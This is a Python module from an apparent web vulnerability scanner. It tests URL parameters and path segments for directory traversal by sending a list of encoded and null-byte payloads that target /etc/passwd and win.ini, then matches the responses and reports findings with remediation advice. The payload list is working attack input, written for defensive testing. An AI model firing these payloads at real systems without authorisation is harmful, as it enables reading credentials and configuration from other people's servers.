# Directory traversal module (active).
#
# Tests URL parameters and path segments for traversal vulnerabilities.
# We look for classic ../ sequences, encoded variants, and null byte tricks.
#
# Payloads are sent with raw_url=True. Left to its own devices the HTTP
# library "helpfully" resolves /files/../../etc/passwd to /etc/passwd and
# re-encodes %2F to %252F, so the server never sees the traversal at all.

import re
from urllib.parse import urlparse

from colorama import Fore, Style

from utils.http import get
from utils.params import get_param, set_param
from utils.severity import finding, badge, HIGH, CONFIRMED


# Common parameters that developers use for file paths or page names.
PATH_PARAMS = [
    "file", "path", "page", "template", "include", "doc", "document",
    "folder", "root", "dir", "load", "read", "display", "show",
    "content", "layout", "conf", "config", "name", "view", "download",
    "filename", "img", "image", "pdf", "lang", "locale", "theme",
]

# Traversal payloads ordered from basic to encoded. Sent exactly as written.
TRAVERSAL_PAYLOADS = [
    "../../../../../../etc/passwd",
    "..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "....//....//....//....//....//....//etc/passwd",
    "..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd",
    "/etc/passwd",
    "../../../../../../etc/passwd%00",
    "../../../../../../etc/passwd%00.jpg",
    # Windows targets
    "..%5C..%5C..%5C..%5C..%5C..%5Cwindows%5Cwin.ini",
    "..%2F..%2F..%2F..%2F..%2F..%2Fwindows%2Fwin.ini",
]

# A real passwd line, not just the words "/bin/bash" (which appear on any
# Linux tutorial page and used to trigger this check).
UNIX_HIT    = re.compile(r"root:[^:\n]{0,40}:0:0:[^:\n]*:[^:\n]*:")
WINDOWS_HIT = re.compile(r"\[fonts\].{0,400}\[extensions\]|for 16-bit app support", re.I | re.S)


def _traversal_hit(text):
    m = UNIX_HIT.search(text) or WINDOWS_HIT.search(text)
    return m.group(0)[:80] if m else None


def test_params(points):
    """
    Fuzz query parameters that look like file paths: known names first
    (file=, path=, ...), plus any parameter whose current value contains a
    dot or slash, which suggests it is already handling a file name.
    """
    findings = []

    for url, param in points:
        value = get_param(url, param)
        if param.lower() not in PATH_PARAMS and not re.search(r"[./\\]", value):
            continue

        baseline = get(url)
        if baseline is not None and _traversal_hit(baseline.text):
            continue   # the page shows passwd-like text without our help

        for payload in TRAVERSAL_PAYLOADS:
            fuzzed = set_param(url, param, payload, raw=True)
            resp   = get(fuzzed, raw_url=True)
            if resp is None:
                continue

            hit = _traversal_hit(resp.text)
            if hit:
                findings.append(finding(
                    title       = f"Directory Traversal via '{param}' Parameter",
                    severity    = HIGH,
                    confidence  = CONFIRMED,
                    description = (
                        f"The '{param}' parameter on {urlparse(url).path} is vulnerable to directory traversal. "
                        f"Sending '{payload}' caused the server to return system file content."
                    ),
                    impact      = (
                        "An attacker can read arbitrary files from the server, including "
                        "configuration files, credentials, and source code."
                    ),
                    remediation = (
                        "Validate and sanitise all file path inputs. Use an allowlist of "
                        "permitted filenames rather than accepting user-supplied paths. "
                        "Resolve the canonical path and confirm it falls within the expected directory."
                    ),
                    # One matching line is enough proof. Don't copy the file into the report.
                    evidence    = f"Payload: {payload}\nMatched: {hit}",
                    url         = fuzzed,
                ))
                break   # one confirmed traversal per parameter is enough evidence

    return findings


def test_path_segments(base_url):
    """
    Test traversal via path segments in the URL itself. Some applications
    and misconfigured reverse proxies / alias rules map URL segments
    straight onto the filesystem.
    """
    findings = []
    hops     = "../" * 6
    enc_hops = "..%2F" * 6

    targets = []
    for prefix in ("/files/", "/static/", "/download/", "/include/", "/assets/", "/wp-content/uploads/"):
        targets.append(f"{base_url}{prefix}{hops}etc/passwd")
        targets.append(f"{base_url}{prefix}{enc_hops}etc%2Fpasswd")

    for url in targets:
        resp = get(url, raw_url=True)
        if resp is None:
            continue
        hit = _traversal_hit(resp.text)
        if hit:
            findings.append(finding(
                title       = "Directory Traversal via URL Path Segment",
                severity    = HIGH,
                confidence  = CONFIRMED,
                description = "A traversal payload embedded in the URL path returned system file content.",
                impact      = "Arbitrary file read from the server filesystem.",
                remediation = (
                    "Normalise and validate URL paths server-side before using them to "
                    "construct file system paths. Reject any path containing '..' sequences."
                ),
                evidence    = f"Matched: {hit}",
                url         = url,
            ))
            break

    return findings


def run(base_url, points=None):
    print(f"{Fore.CYAN}[*] Testing for directory traversal...{Style.RESET_ALL}")
    findings = test_params(points or []) + test_path_segments(base_url)

    for f in findings:
        print(f"  {badge(f['severity'])} {f['title']}")

    if not findings:
        print(f"{Fore.GREEN}[+] No traversal vulnerabilities found{Style.RESET_ALL}")

    return findings
